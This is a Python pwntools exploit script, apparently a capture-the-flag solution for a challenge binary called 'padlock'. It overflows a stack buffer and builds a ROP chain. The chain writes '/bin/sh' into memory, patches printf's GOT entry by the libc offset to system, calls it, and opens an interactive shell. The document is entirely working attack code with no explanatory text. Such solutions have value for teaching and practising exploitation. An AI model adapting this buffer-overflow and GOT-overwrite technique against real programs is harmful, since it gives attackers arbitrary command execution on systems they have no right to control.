#!/usr/bin/env python3 
from pwn import * 

context.binary =elf = ELF("./padlock", checksec=False)
libc = ELF("./libc.so.6", checksec=False)
p = process(elf.path)

offset = 88

printf_plt = elf.plt['printf']
printf_got = elf.got['printf']


delta= libc.sym['system'] - libc.sym['printf']
delta &= 0xffffffffffffffff 

binish = u64(b"/bin/sh\x00")
vault = elf.sym.vault
pop_rdi = elf.sym.pop_rdi_ret
pop_rsi = elf.sym.pop_rsi_ret
add_what_where = elf.sym.add_what_where
ret = elf.sym.ret_gadget

payload = flat(
    b"A" * offset,
    p64(pop_rdi),
    p64(vault),
    p64(pop_rsi),
    p64(binish),
    p64(add_what_where),

    p64(pop_rdi),
    p64(printf_got),
    p64(pop_rsi),
    p64(delta),
    p64(add_what_where),

    p64(pop_rdi),
    p64(vault),
    p64(ret),
    p64(printf_plt)
   
)

p.recvuntil(b"Decimal combination:")
p.send(payload)

p.interactive()